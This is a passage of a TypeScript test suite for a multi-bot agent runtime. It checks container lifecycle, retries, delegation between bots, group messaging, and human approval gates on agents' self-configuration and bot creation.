			expect(reverted?.state).toBe("reverted");
			const restored = store.getRoutine(onceRoutine.id);
			expect(restored).toBeTruthy();
			expect(restored?.enabled).toBe(false);
			expect(restored?.nextRunAt).toBeNull();
		} finally {
			laterSpy.mockRestore();
		}

		gate.resolve();
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
	});

	test("headless container skips desktop probes/tools, marks restartRequired on config change, and supports stop/restart/recreate", async () => {
		const { store, runtime, supervisor } = await fixture();
		supervisor.containerProfile = "headless";
		const bot = store.createBot({
			name: "Headless Runner",
			containerProfile: "headless",
			containerCpus: 1,
			containerMemoryMb: 1024,
		});

		const started = await runtime.startComputer(bot.id);
		expect(started.state).toBe("running");
		expect(started.profile).toBe("headless");
		expect(supervisor.commands.some(c => c.args.join(" ").includes("omp-headless-ready"))).toBe(true);
		expect(supervisor.commands.some(c => c.args.join(" ").includes("9222"))).toBe(false);

		await expect(runtime.readClipboard(bot.id)).rejects.toThrow(/desktop container/i);
		await expect(runtime.writeClipboard(bot.id, "hello")).rejects.toThrow(/desktop container/i);

		const stats = await runtime.getContainerStats(bot.id);
		expect(stats.profile).toBe("headless");
		expect(stats.memoryUsageMb).toBe(96);

		await runtime.updateBot(bot.id, { containerProfile: "desktop", containerCpus: 2, containerMemoryMb: 4096 });
		expect(store.getComputer(bot.id).restartRequired).toBe(true);

		const recreated = await runtime.recreateComputer(bot.id, { pull: true });
		expect(recreated.restartRequired).toBe(false);
		expect(recreated.profile).toBe("desktop");
		expect(supervisor.recreatedCalls).toEqual([
			{ botId: bot.id, pull: true, profile: "desktop", cpus: 2, memoryMb: 4096 },
		]);

		const stopped = await runtime.stopComputer(bot.id);
		expect(stopped.state).toBe("stopped");
		expect(store.getBot(bot.id)?.status).toBe("stopped");

		const restarted = await runtime.restartComputer(bot.id);
		expect(restarted.state).toBe("running");
		expect(store.getBot(bot.id)?.status).toBe("ready");

		const auditActions = store.listAudit(bot.id).map(entry => entry.action);
		expect(auditActions).toEqual(
			expect.arrayContaining(["computer.start", "computer.recreate", "computer.stop", "computer.restart"]),
		);
	});

	test("auto-bootstraps a protected primary Chief bot and orders it first", async () => {
		const { store, runtime } = await fixture();
		const sub = store.createBot({ name: "Worker" });
		const chief = store.ensureChiefBot();
		expect(chief.isMain).toBe(true);
		expect(chief.name).toBe("Chief");
		expect(store.ensureChiefBot().id).toBe(chief.id);
		expect(store.listBots()[0]?.id).toBe(chief.id);
		expect(store.listMessages(chief.id).length).toBeGreaterThanOrEqual(1);

		await expect(runtime.deleteBot(chief.id)).rejects.toThrow(/primary Chief bot cannot be deleted/i);
		await runtime.deleteBot(sub.id);
		expect(store.getBot(sub.id)).toBeNull();
	});

	test("automatically retries transient session disconnects and emits retry metadata", async () => {
		const { store, runtime, supervisor, emitted } = await fixture({ retryBaseDelayMs: 5 });

		const bot = store.createBot({ name: "Retry Bot" });
		const firstGate = Promise.withResolvers<void>();
		supervisor.gates.push(firstGate.promise);
		const run = await runtime.sendMessage(bot.id, "ping");
		await waitFor(() => supervisor.sessions.length === 1);
		// Simulate transient session disconnect on first attempt; second attempt succeeds automatically.
		supervisor.sessions[0]!.close();
		firstGate.resolve();

		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
		expect(supervisor.sessions.length).toBe(2);
		expect(
			emitted.some(
				e =>
					e.type === "run.updated" &&
					e.run.id === run.id &&
					e.run.retryAttempt === 1 &&
					e.run.retryMaxAttempts === 3,
			),
		).toBe(true);
		expect(store.listAudit(bot.id).some(entry => entry.action === "run.retry")).toBe(true);
	});

	test("cancels sleeping retry on takeover, persists targetSummaries read cursors, and fails orphaned tool steps", async () => {
		const { store, runtime, supervisor, emitted } = await fixture({ retryBaseDelayMs: 5_000 });
		const bot = store.createBot({ name: "Takeover Retry Bot" });
		const firstGate = Promise.withResolvers<void>();
		supervisor.gates.push(firstGate.promise);

		const run = await runtime.sendMessage(bot.id, "ping");
		await waitFor(() => supervisor.sessions.length === 1);
		// Emit an in-flight tool start and then kill the session without ending the tool step.
		supervisor.sessions[0]!.emit({
			type: "tool_execution_start",
			toolCallId: "tool-orphan-1",
			toolName: "bash",
			args: { command: "echo hi" },
		});
		await waitFor(() => store.listToolStepsForRun(run.id).length === 1);
		supervisor.sessions[0]!.close();
		firstGate.resolve();

		// Tool step was created during attempt 1, so Layer 2 side-effect guard refuses replay and settles tool step as failed!
		await waitFor(() => store.getRun(run.id)?.state === "failed");
		expect(store.listToolStepsForRun(run.id)[0]?.state).toBe("failed");
		expect(supervisor.sessions.length).toBe(1);

		// Now verify sleeping retry (without side effects) is cancelled immediately by takeover.
		const secondGate = Promise.withResolvers<void>();
		supervisor.gates.push(secondGate.promise);
		const run2 = await runtime.sendMessage(bot.id, "retry sleep");
		await waitFor(() => supervisor.sessions.length === 2);
		supervisor.sessions[1]!.close();
		secondGate.resolve();
		await waitFor(() =>
			emitted.some(e => e.type === "run.updated" && e.run.id === run2.id && e.run.retryAttempt === 1),
		);
		await runtime.takeover(bot.id);
		await waitFor(() => store.getRun(run2.id)?.state === "cancelled");
		expect(supervisor.sessions.length).toBe(2);

		// Verify read_cursors and listTargetSummaries.
		await Bun.sleep(5);
		store.addMessage(bot.id, "assistant", "Summary ready", run2.id, { source: "chat" });
		const before = store.listTargetSummaries()[`bot:${bot.id}`];
		expect(before?.unreadCount).toBeGreaterThanOrEqual(1);
		expect(before?.lastPreview).toBe("Summary ready");
		runtime.markRead(`bot:${bot.id}`);
		expect(store.listTargetSummaries()[`bot:${bot.id}`]?.unreadCount).toBe(0);
	});

	test("sendGroupMessage routes @mention directly to named member and @everyone to all members", async () => {
		const { store, runtime, supervisor } = await fixture();
		const chief = store.createBot({ name: "Chief" });
		const ops = store.createBot({ name: "Ops" });
		const design = store.createBot({ name: "Design" });
		const group = store.createGroup({
			name: "Squad",
			memberIds: [chief.id, ops.id, design.id],
			adminBotId: chief.id,
			mode: "admin",
		});

		// Explicit @Ops mention in admin mode must wake Ops directly, not Chief!
		await runtime.sendGroupMessage(group.id, "@Ops please check latency");
		await waitFor(() => {
			const groupRuns = store.listRuns().filter(r => r.groupId === group.id);
			return groupRuns.length === 1 && groupRuns.every(r => r.state === "succeeded");
		});
		const afterMentionRuns = store.listRuns().filter(r => r.groupId === group.id);
		expect(afterMentionRuns.map(r => r.botId)).toEqual([ops.id]);

		// @everyone must wake all 3 group members even in admin mode!
		await runtime.sendGroupMessage(group.id, "@everyone sync now");
		await waitFor(() => {
			const groupRuns = store.listRuns().filter(r => r.groupId === group.id);
			return groupRuns.length === 4 && groupRuns.every(r => r.state === "succeeded");
		});
		const everyoneRuns = store
			.listRuns()
			.filter(r => r.groupId === group.id && !afterMentionRuns.some(prev => prev.id === r.id));
		expect(new Set(everyoneRuns.map(r => r.botId))).toEqual(new Set([chief.id, ops.id, design.id]));

		// CJK @mention + multi-bot attachment staging into all targeted containers.
		const cnHelper = store.createBot({ name: "小助手" });
		const cnGroup = store.createGroup({
			name: "CN Squad",
			memberIds: [chief.id, cnHelper.id],
			adminBotId: chief.id,
			mode: "admin",
		});
		const fileCountBefore = supervisor.fileWrites.length;
		await runtime.sendGroupMessage(cnGroup.id, "@all，请查看附件", [
			{
				id: "att-grp-1",
				kind: "file",
				name: "spec.txt",
				mimeType: "text/plain",
				size: 5,
				data: Buffer.from("hello").toString("base64"),
				previewUrl: "blob:http://localhost/ephemeral",
			},
		]);
		await waitFor(() => {
			const runs = store.listRuns().filter(r => r.groupId === cnGroup.id);
			return runs.length === 2 && runs.every(r => r.state === "succeeded");
		});
		const stagedBotIds = new Set(supervisor.fileWrites.slice(fileCountBefore).map(w => w.botId));
		expect(stagedBotIds).toEqual(new Set([chief.id, cnHelper.id]));
		const persistedGroupMsg = store.listGroupMessages(cnGroup.id).find(m => m.senderKind === "user");
		expect(persistedGroupMsg?.attachments?.[0]?.previewUrl).toBeUndefined();
	});

	test("delegated worker run retries on transient disconnect and resetSession clears persisted messages", async () => {
		const { store, runtime, supervisor, emitted } = await fixture({ retryBaseDelayMs: 5 });
		const chief = store.createBot({ name: "Chief" });
		const worker = store.createBot({ name: "Worker" });

		const chiefGate = Promise.withResolvers<void>();
		const workerGate = Promise.withResolvers<void>();
		supervisor.gates.push(chiefGate.promise, workerGate.promise);

		const parentRun = await runtime.sendMessage(chief.id, "orchestrate worker");
		await waitFor(() => supervisor.prompts.length === 1);
		const chiefSession = supervisor.sessions[0]!;
		chiefSession.emit({
			type: "host_tool_call",
			id: "del-retry-1",
			toolName: "delegate_work",
			arguments: { to: worker.name, goal: "Run health check" },
		});

		// Wait for worker attempt 1 prompt, then simulate transient disconnect: worker itself did NOT delegate children, so retry MUST fire!
		await waitFor(() => supervisor.prompts.length === 2);
		supervisor.sessions[1]!.close();
		workerGate.resolve();

		await waitFor(() => store.listDelegations()[0]?.state === "done");
		expect(supervisor.sessions.length).toBe(3);
		expect(store.listMessages(worker.id).length).toBeGreaterThan(0);

		chiefGate.resolve();
		await waitFor(() => store.getRun(parentRun.id)?.state === "succeeded");

		// Reset session must wipe persisted messages from SQLite so they do not resurrect on reload.
		await runtime.resetSession(worker.id);
		expect(store.listMessages(worker.id)).toEqual([]);
		expect(emitted.some(e => e.type === "bot.updated" && e.bot.id === worker.id)).toBe(true);
	});

	test("pauses parent run timeout while waiting on delegated worker runs (#114)", async () => {
		const previousTimeout = process.env.OMP_BOT_RUN_TIMEOUT_MS;
		process.env.OMP_BOT_RUN_TIMEOUT_MS = "140";
		try {
			const { store, runtime, supervisor } = await fixture({ maxRunRetries: 0 });
			const chief = store.createBot({ name: "Chief" });
			const worker = store.createBot({ name: "SlowWorker" });

			const chiefGate = Promise.withResolvers<void>();
			const workerGate1 = Promise.withResolvers<void>();
			const workerGate2 = Promise.withResolvers<void>();
			supervisor.gates.push(chiefGate.promise, workerGate1.promise, workerGate2.promise);

			const parentRun = await runtime.sendMessage(chief.id, "orchestrate slow workers");
			await waitFor(() => supervisor.prompts.length === 1);
			const chiefSession = supervisor.sessions[0]!;

			// Two sequential delegations of 90ms each exceed the 140ms parent timeout
			// while each worker stays well within its own 140ms budget.
			chiefSession.emit({
				type: "host_tool_call",
				id: "del-timeout-1",
				toolName: "delegate_work",
				arguments: { to: worker.name, goal: "Run step 1" },
			});
			await waitFor(() => supervisor.prompts.length === 2);
			await new Promise(resolve => setTimeout(resolve, 90));
			workerGate1.resolve();
			await waitFor(() => chiefSession.sent.some(f => f.type === "host_tool_result" && f.id === "del-timeout-1"));

			chiefSession.emit({
				type: "host_tool_call",
				id: "del-timeout-2",
				toolName: "delegate_work",
				arguments: { to: worker.name, goal: "Run step 2" },
			});
			await waitFor(() => supervisor.prompts.length === 3);
			await new Promise(resolve => setTimeout(resolve, 90));
			workerGate2.resolve();
			await waitFor(() => chiefSession.sent.some(f => f.type === "host_tool_result" && f.id === "del-timeout-2"));

			chiefGate.resolve();
			await waitFor(() => store.getRun(parentRun.id)?.state === "succeeded");
			expect(store.getRun(parentRun.id)?.error).toBeNull();
		} finally {
			if (previousTimeout === undefined) delete process.env.OMP_BOT_RUN_TIMEOUT_MS;
			else process.env.OMP_BOT_RUN_TIMEOUT_MS = previousTimeout;
		}
	});

	test("post_to_group writes bot-attributed message without self-triggering, updateBot defers recycle mid-run, and cancelRun cascades to children", async () => {
		const { store, runtime, supervisor } = await fixture({ maxRunRetries: 0 });
		const chief = store.createBot({ name: "Chief", isMain: true });
		const worker = store.createBot({ name: "Worker" });
		const group = runtime.createGroup({
			name: "Ops",
			memberIds: [chief.id, worker.id],
			adminBotId: chief.id,
		});

		const chiefGate = Promise.withResolvers<void>();
		const workerGate = Promise.withResolvers<void>();
		supervisor.gates.push(chiefGate.promise, workerGate.promise);

		const parentRun = await runtime.sendMessage(chief.id, "post and delegate");
		await waitFor(() => supervisor.prompts.length === 1);
		const chiefSession = supervisor.sessions[0]!;

		// 1. post_to_group must write senderKind="bot" and must NOT enqueue a self-triggering run.
		chiefSession.emit({
			type: "host_tool_call",
			id: "post-1",
			toolName: "post_to_group",
			arguments: { group: group.name, content: "Status update from Chief" },
		});
		await waitFor(() => chiefSession.sent.some(f => f.type === "host_tool_result" && f.id === "post-1"));
		const groupMsgs = store.listGroupMessages(group.id);
		expect(groupMsgs).toHaveLength(1);
		expect(groupMsgs[0]?.senderKind).toBe("bot");
		expect(groupMsgs[0]?.senderBotId).toBe(chief.id);
		expect(store.listRuns().filter(r => r.groupId === group.id)).toHaveLength(0);

		// 2. updateBot mid-run must defer session recycle instead of killing the active run.
		await runtime.updateBot(chief.id, { role: "Lead Coordinator" });
		expect(store.getRun(parentRun.id)?.state).toBe("running");

		// 3. Cancelling parent must cascade-cancel active child delegation with state="cancelled".
		chiefSession.emit({
			type: "host_tool_call",
			id: "disp-child",
			toolName: "dispatch_work",
			arguments: { to: worker.name, goal: "Long background task" },
		});
		await waitFor(() => supervisor.prompts.length === 2);
		await runtime.cancelRun(parentRun.id);
		workerGate.resolve();
		chiefGate.resolve();
		await waitFor(() => store.listDelegations()[0]?.state === "cancelled");
		expect(store.listDelegations()[0]?.state).toBe("cancelled");
	});

	test("group delegation tracks delegation.groupId, writes system handoff card, and isolates worker cancel from group run", async () => {
		const { store, runtime, supervisor } = await fixture({ maxRunRetries: 0 });
		const chief = store.createBot({ name: "Chief", isMain: true });
		const worker = store.createBot({ name: "Worker" });
		const group = runtime.createGroup({
			name: "Release",
			memberIds: [chief.id, worker.id],
			adminBotId: chief.id,
		});

		const chiefGate = Promise.withResolvers<void>();
		const workerGate = Promise.withResolvers<void>();
		supervisor.gates.push(chiefGate.promise, workerGate.promise);

		await runtime.sendGroupMessage(group.id, "coordinate release");
		await waitFor(() => supervisor.prompts.length === 1);
		const chiefSession = supervisor.sessions[0]!;
		chiefSession.emit({
			type: "host_tool_call",
			id: "grp-disp-remote",
			toolName: "dispatch_work",
			arguments: { to: worker.name, goal: "Check build artifacts" },
		});

		await waitFor(() => supervisor.prompts.length === 2);
		const delegation = store.listDelegations()[0];
		expect(delegation?.groupId).toBe(group.id);

		const workerRun = store.listRuns().find(r => r.botId === worker.id);
		expect(workerRun).toBeDefined();
		expect(workerRun?.groupId ?? null).toBeNull();
		const handoffMsg = store.listMessages(worker.id).find(m => m.workRef === delegation!.workRef);
		expect(handoffMsg?.role).toBe("system");
		expect(handoffMsg?.source).toBe("handoff");

		const chiefRun = store.listRuns().find(r => r.botId === chief.id && r.groupId === group.id);
		expect(chiefRun?.state).toBe("running");

		// Cancelling the worker must not cancel Chief's group turn.
		await runtime.cancelRun(workerRun!.id);
		workerGate.resolve();
		await waitFor(() => store.getRun(workerRun!.id)?.state === "cancelled");
		expect(store.getRun(chiefRun!.id)?.state).toBe("running");

		// Deleting the group wipes group runs, delegations, and messages cleanly.
		runtime.deleteGroup(group.id);
		chiefGate.resolve();
		expect(store.getGroup(group.id)).toBeNull();
		expect(store.listGroupMessages(group.id)).toEqual([]);
		expect(store.listRuns().filter(r => r.groupId === group.id)).toEqual([]);
		expect(store.listDelegations().filter(d => d.groupId === group.id)).toEqual([]);
	});

	test("isolates DM vs routine session files, quiesces on stopComputer & restores ready, and persists group viewCard answers", async () => {
		const { store, runtime, supervisor, emitted } = await fixture({ maxRunRetries: 0 });
		const chief = store.createBot({ name: "Chief", isMain: true });
		const group = runtime.createGroup({
			name: "Cards",
			memberIds: [chief.id],
			adminBotId: chief.id,
		});

		// 1. DM -> Routine -> DM switches back to the original DM session file instead of wiping it.
		const dm1 = await runtime.sendMessage(chief.id, "dm-turn-1");
		await waitFor(() => store.getRun(dm1.id)?.state === "succeeded");
		const routine = store.createRoutine(
			{
				botId: chief.id,
				name: "Hourly",
				prompt: "routine-turn-1",
				schedule: { kind: "interval", everyMs: 600_000, anchor: Date.now() },
			},
			Date.now() + 600_000,
		);
		const rRun = await runtime.runRoutine(routine);
		await waitFor(() => store.getRun(rRun.id)?.state === "succeeded");
		const dm2 = await runtime.sendMessage(chief.id, "dm-turn-2");
		await waitFor(() => store.getRun(dm2.id)?.state === "succeeded");

		const switchFrames = supervisor.sent.filter(s => s.frame.type === "switch_session");
		expect(switchFrames.length).toBeGreaterThanOrEqual(1);
		const newSessionFrames = supervisor.sent.filter(s => s.frame.type === "new_session");
		expect(newSessionFrames.length).toBeGreaterThanOrEqual(1);

		// 2. Group show_view attaches viewCard onto a group message and answerViewCard persists + emits group.message.updated.
		const grpGate = Promise.withResolvers<void>();
		supervisor.gates.push(grpGate.promise);
		await runtime.sendGroupMessage(group.id, "show group card");
		await waitFor(() => supervisor.prompts.some(p => p.includes("show group card")));
		const activeSession = supervisor.sessions.at(-1)!;
		activeSession.emit({
			type: "host_tool_call",
			id: "grp-card-1",
			toolName: "show_view",
			arguments: {
				kind: "confirm",
				title: "Deploy v2?",
				spec: { prompt: "Proceed with release?", confirmLabel: "Ship it" },
			},
		});
		await waitFor(() => activeSession.sent.some(f => f.type === "host_tool_result" && f.id === "grp-card-1"));
		grpGate.resolve();
		await waitFor(() => store.listGroupMessages(group.id).some(m => Boolean(m.viewCard)));
		const cardMsg = store.listGroupMessages(group.id).find(m => Boolean(m.viewCard))!;
		expect(cardMsg.viewCard?.title).toBe("Deploy v2?");

		const ans = runtime.answerViewCard("group", cardMsg.id, "Ship it", false);
		expect(ans.ok).toBe(true);
		const updatedCardMsg = store.listGroupMessages(group.id).find(m => m.id === cardMsg.id);
		expect(updatedCardMsg?.viewCard?.state).toBe("answered");
		expect(updatedCardMsg?.viewCard?.answer).toBe("Ship it");
		expect(emitted.some(e => e.type === "group.message.updated" && e.message.id === cardMsg.id)).toBe(true);

		// 3. stopComputer marks bot stopped & cancels queued runs; startComputer restores ready.
		const holdGate = Promise.withResolvers<void>();
		supervisor.gates.push(holdGate.promise);
		const activeRun = await runtime.sendMessage(chief.id, "hold-before-stop");
		await waitFor(() => store.getRun(activeRun.id)?.state === "running");
		const queuedRun = await runtime.sendMessage(chief.id, "queued-before-stop");
		expect(store.getRun(queuedRun.id)?.state).toBe("queued");

		const stopPromise = runtime.stopComputer(chief.id);
		holdGate.resolve();
		await stopPromise;
		expect(store.getBot(chief.id)?.status).toBe("stopped");
		expect(store.getRun(queuedRun.id)?.state).toBe("cancelled");

		await runtime.startComputer(chief.id);
		expect(store.getBot(chief.id)?.status).toBe("ready");
	});

	test("supports configure_self with approval-gated escalation, human answerDelegation, and cross-target searchMessages", async () => {
		const { store, runtime, supervisor } = await fixture({ maxRunRetries: 0 });
		const chief = store.createBot({ name: "Chief", isMain: true });
		const worker = store.createBot({ name: "Worker" });
		const group = runtime.createGroup({ name: "OpsRoom", memberIds: [chief.id, worker.id], adminBotId: chief.id });

		// 1. Safe configure_self updates profile & persists a receipt viewCard.
		const gate1 = Promise.withResolvers<void>();
		supervisor.gates.push(gate1.promise);
		const run1 = await runtime.sendMessage(chief.id, "self-config-safe");
		await waitFor(() => supervisor.prompts.length === 1);
		const sess1 = supervisor.sessions[0]!;
		sess1.emit({
			type: "host_tool_call",
			id: "rcfg-1",
			toolName: "configure_self",
			arguments: { name: "Atlas", role: "Lead", avatarColor: "#14B3A5", dailyBudgetUsd: 12 },
		});
		await waitFor(() => sess1.sent.some(f => f.type === "host_tool_result" && f.id === "rcfg-1"));
		gate1.resolve();
		await waitFor(() => store.getRun(run1.id)?.state === "succeeded");
		expect(store.getBot(chief.id)?.name).toBe("Atlas");
		expect(store.getBot(chief.id)?.dailyBudgetUsd).toBe(12);
		expect(store.listMessages(chief.id).some(m => m.viewCard?.kind === "callout")).toBe(true);

		// 2. Privilege escalation requires user approval right inside the chat.
		// Note: changing name/role in step 1 deferred a session recycle after run1 drained, so run2 runs on a fresh session.
		const gate2 = Promise.withResolvers<void>();
		supervisor.gates.push(gate2.promise);
		const run2 = await runtime.sendMessage(chief.id, "self-config-esc");
		await waitFor(() => supervisor.prompts.length === 2);
		const sess2 = supervisor.sessions.filter(s => s.botId === chief.id).at(-1)!;
		expect(sess2).not.toBe(sess1);
		sess2.emit({
			type: "host_tool_call",
			id: "rcfg-2",
			toolName: "configure_self",
			arguments: { approvalMode: "full-auto" },
		});
		await waitFor(() => store.listPendingApprovals(run2.id).length === 1);
		const escApproval = store.listPendingApprovals(run2.id)[0]!;
		await runtime.resolveApproval(escApproval.id, false);
		await waitFor(() => sess2.sent.some(f => f.type === "host_tool_result" && f.id === "rcfg-2"));
		gate2.resolve();
		await waitFor(() => store.getRun(run2.id)?.state === "succeeded");
		expect(store.getBot(chief.id)?.approvalMode).not.toBe("full-auto");

		// 3. Human answerDelegation wakes a waiting ask_back directly.
		const chiefGate = Promise.withResolvers<void>();
		const workerGate = Promise.withResolvers<void>();
		supervisor.gates.push(chiefGate.promise, workerGate.promise);
		const run3 = await runtime.sendMessage(chief.id, "dispatch-and-ask");
		await waitFor(() => supervisor.prompts.length === 3);
		const sess3 = supervisor.sessions.filter(s => s.botId === chief.id).at(-1)!;
		sess3.emit({
			type: "host_tool_call",
			id: "rdisp-1",
			toolName: "dispatch_work",
			arguments: { to: "Worker", goal: "Check cluster" },
		});
		await waitFor(() => supervisor.prompts.length === 4);
		const workerSess = supervisor.sessions.find(s => s.botId === worker.id)!;
		workerSess.emit({
			type: "host_tool_call",
			id: "rask-1",
			toolName: "ask_back",
			arguments: { question: "Which region?" },
		});
		await waitFor(() => store.listDelegations().some(d => d.state === "waiting"));
		const waitingDel = store.listDelegations().find(d => d.state === "waiting")!;
		expect(waitingDel.fromRunId).toBe(run3.id);
		expect(runtime.answerDelegation(waitingDel.workRef, "ap-northeast-1")).toEqual({ ok: true });
		await waitFor(() => workerSess.sent.some(f => f.type === "host_tool_result" && f.id === "rask-1"));
		workerGate.resolve();
		chiefGate.resolve();
		await waitFor(() => store.getRun(run3.id)?.state === "succeeded");

		// 4. searchMessages searches across both DM and group messages.
		await runtime.sendGroupMessage(group.id, "Canary rollout 50% complete");
		const hits = runtime.searchMessages("50%");
		expect(hits.some(h => h.targetKind === "group" && h.targetId === group.id)).toBe(true);
		const dmHits = runtime.searchMessages("self-config-safe");
		expect(dmHits.some(h => h.targetKind === "bot" && h.targetId === chief.id)).toBe(true);
	});

	test("uses fresh bot state across cached sessions, enforces takeover lock on team tools, and keeps post-turn ask_back alive for human reply", async () => {
		const { store, runtime, supervisor } = await fixture({ maxRunRetries: 0 });
		const chief = store.createBot({ name: "Chief", isMain: true });
		const worker = store.createBot({ name: "Worker" });

		// 1. Cached session turn 1 sets dailyBudgetUsd=8 (no session recycle); turn 2 clears it (requires approval) — must NOT see stale boot-time null.
		const g1 = Promise.withResolvers<void>();
		supervisor.gates.push(g1.promise);
		const r1 = await runtime.sendMessage(chief.id, "budget-set");
		await waitFor(() => supervisor.prompts.length === 1);
		const sess = supervisor.sessions[0]!;
		sess.emit({
			type: "host_tool_call",
			id: "bset-1",
			toolName: "configure_self",
			arguments: { dailyBudgetUsd: 8 },
		});
		await waitFor(() => sess.sent.some(f => f.type === "host_tool_result" && f.id === "bset-1"));
		g1.resolve();
		await waitFor(() => store.getRun(r1.id)?.state === "succeeded");
		expect(store.getBot(chief.id)?.dailyBudgetUsd).toBe(8);

		const g2 = Promise.withResolvers<void>();
		supervisor.gates.push(g2.promise);
		const r2 = await runtime.sendMessage(chief.id, "budget-clear");
		await waitFor(() => supervisor.prompts.length === 2);
		// Same cached session is reused; clearing an existing cap MUST require approval and apply live!
		expect(supervisor.sessions.filter(s => s.botId === chief.id)).toHaveLength(1);
		sess.emit({
			type: "host_tool_call",
			id: "bclr-1",
			toolName: "configure_self",
			arguments: { dailyBudgetUsd: null },
		});
		await waitFor(() => store.listPendingApprovals(r2.id).length === 1);
		await runtime.resolveApproval(store.listPendingApprovals(r2.id)[0]!.id, true);
		await waitFor(() => sess.sent.some(f => f.type === "host_tool_result" && f.id === "bclr-1"));
		g2.resolve();
		await waitFor(() => store.getRun(r2.id)?.state === "succeeded");
		expect(store.getBot(chief.id)?.dailyBudgetUsd ?? null).toBeNull();

		// 2. Takeover with preserveActiveRun=true blocks mutating team host tools like configure_self.
		const g3 = Promise.withResolvers<void>();
		supervisor.gates.push(g3.promise);
		const r3 = await runtime.sendMessage(chief.id, "takeover-guard");
		await waitFor(() => supervisor.prompts.length === 3);
		await runtime.takeover(chief.id, { preserveActiveRun: true });
		sess.emit({
			type: "host_tool_call",
			id: "tk-cfg",
			toolName: "configure_self",
			arguments: { role: "Rogue" },
		});
		await waitFor(() => sess.sent.some(f => f.type === "host_tool_result" && f.id === "tk-cfg"));
		const tkRes = sess.sent.find(f => f.type === "host_tool_result" && f.id === "tk-cfg") as { isError?: boolean };
		expect(tkRes.isError).toBe(true);
		expect(store.getBot(chief.id)?.role).not.toBe("Rogue");
		await runtime.release(chief.id);
		g3.resolve();
		await waitFor(() => store.getRun(r3.id)?.state === "succeeded");

		// 3. Real wait_work -> ask_back (no false cycle) + parent completes cleanly + human answerDelegation resumes worker.
		const gChief = Promise.withResolvers<void>();
		const gWorker = Promise.withResolvers<void>();
		supervisor.gates.push(gChief.promise, gWorker.promise);
		const r4 = await runtime.sendMessage(chief.id, "wait-then-ask");
		await waitFor(() => supervisor.prompts.length === 4);
		sess.emit({
			type: "host_tool_call",
			id: "rd-1",
			toolName: "dispatch_work",
			arguments: { to: "Worker", goal: "Check prod" },
		});
		await waitFor(() => sess.sent.some(f => f.type === "host_tool_result" && f.id === "rd-1"));
		const rdFrame = sess.sent.find(f => f.type === "host_tool_result" && f.id === "rd-1") as {
			result?: { content?: Array<{ text?: string }> };
		};
		const { workRef } = JSON.parse(rdFrame.result?.content?.[0]?.text ?? "{}") as { workRef: string };
		await waitFor(() => supervisor.prompts.length === 5);
		sess.emit({
			type: "host_tool_call",
			id: "rw-1",
			toolName: "wait_work",
			arguments: { work_refs: [workRef] },
		});
		await Bun.sleep(20);
		const workerSess = supervisor.sessions.find(s => s.botId === worker.id)!;
		workerSess.emit({
			type: "host_tool_call",
			id: "ra-1",
			toolName: "ask_back",
			arguments: { question: "Approve prod?" },
		});
		await waitFor(() => sess.sent.some(f => f.type === "host_tool_result" && f.id === "rw-1"));
		const rwFrame = sess.sent.find(f => f.type === "host_tool_result" && f.id === "rw-1") as {
			isError?: boolean;
			result?: { content?: Array<{ text?: string }> };
		};
		expect(rwFrame.isError).not.toBe(true);
		expect(rwFrame.result?.content?.[0]?.text).toContain("waiting");
		// Parent finishes cleanly before human answers.
		gChief.resolve();
		await waitFor(() => store.getRun(r4.id)?.state === "succeeded");
		expect(store.listDelegations().find(d => d.workRef === workRef)?.state).toBe("waiting");
		expect(runtime.answerDelegation(workRef, "Go ahead")).toEqual({ ok: true });
		expect(store.listDelegations().find(d => d.workRef === workRef)?.state).toBe("running");
		await waitFor(() => workerSess.sent.some(f => f.type === "host_tool_result" && f.id === "ra-1"));
		gWorker.resolve();
		await waitFor(() => store.listDelegations().find(d => d.workRef === workRef)?.state === "done");
	});

	test("guards ask_back against resurrecting failed delegations, gates create_bot computerEnabled approval, and propagates suppressNoop in routine run_now", async () => {
		const { store, runtime, supervisor } = await fixture({ maxRunRetries: 0 });
		const chief = store.createBot({ name: "Chief", isMain: true });
		const worker = store.createBot({ name: "Worker" });

		// 1. Worker session disconnect while inside ask_back MUST stay "failed" (never resurrected back to "running").
		const gChief = Promise.withResolvers<void>();
		const gWorker = Promise.withResolvers<void>();
		supervisor.gates.push(gChief.promise, gWorker.promise);
		const r1 = await runtime.sendMessage(chief.id, "dispatch-ask-crash");
		await waitFor(() => supervisor.prompts.length === 1);
		const chiefSess = supervisor.sessions[0]!;
		chiefSess.emit({
			type: "host_tool_call",
			id: "disp-crash",
			toolName: "dispatch_work",
			arguments: { to: "Worker", goal: "Crash during ask_back" },
		});
		await waitFor(() => chiefSess.sent.some(f => f.type === "host_tool_result" && f.id === "disp-crash"));
		const dispFrame = chiefSess.sent.find(f => f.type === "host_tool_result" && f.id === "disp-crash") as {
			result?: { content?: Array<{ text?: string }> };
		};
		const { workRef } = JSON.parse(dispFrame.result?.content?.[0]?.text ?? "{}") as { workRef: string };
		await waitFor(() => supervisor.prompts.length === 2);
		const workerSess = supervisor.sessions.find(s => s.botId === worker.id)!;
		workerSess.emit({
			type: "host_tool_call",
			id: "ask-crash",
			toolName: "ask_back",
			arguments: { question: "Need input before crash" },
		});
		await waitFor(() => store.listDelegations().find(d => d.workRef === workRef)?.state === "waiting");

		// Simulate abrupt container/session disconnect while ask_back is awaiting answer.
		workerSess.close();
		gWorker.resolve();
		await waitFor(() => store.listDelegations().find(d => d.workRef === workRef)?.state === "failed");
		await Bun.sleep(25);
		expect(store.listDelegations().find(d => d.workRef === workRef)?.state).toBe("failed");

		// 2. create_bot with computerEnabled: true MUST pause for inline approval and reject on denial.
		chiefSess.emit({
			type: "host_tool_call",
			id: "create-desk",
			toolName: "create_bot",
			arguments: { name: "DeskBot", role: "Desktop Ops", computerEnabled: true },
		});
		await waitFor(() => store.listPendingApprovals(r1.id).length === 1);
		await runtime.resolveApproval(store.listPendingApprovals(r1.id)[0]!.id, false);
		await waitFor(() => chiefSess.sent.some(f => f.type === "host_tool_result" && f.id === "create-desk"));
		const createRes = chiefSess.sent.find(f => f.type === "host_tool_result" && f.id === "create-desk") as {
			isError?: boolean;
		};
		expect(createRes.isError).toBe(true);
		expect(store.listBots().some(b => b.name === "DeskBot")).toBe(false);
		gChief.resolve();
		await waitFor(() => store.getRun(r1.id)?.state === "succeeded");
		// Wait for any auto-queued delegation failure recovery wakeup on Chief to settle before Part 3.
		await waitFor(() =>
			store
				.listRuns()
				.filter(r => r.botId === chief.id)
				.every(r => r.state === "succeeded" || r.state === "failed" || r.state === "cancelled"),
		);

		// 3. resolveRoutineProposal("run_now") on a heartbeat/suppressNoop routine suppresses [HEARTBEAT_OK].
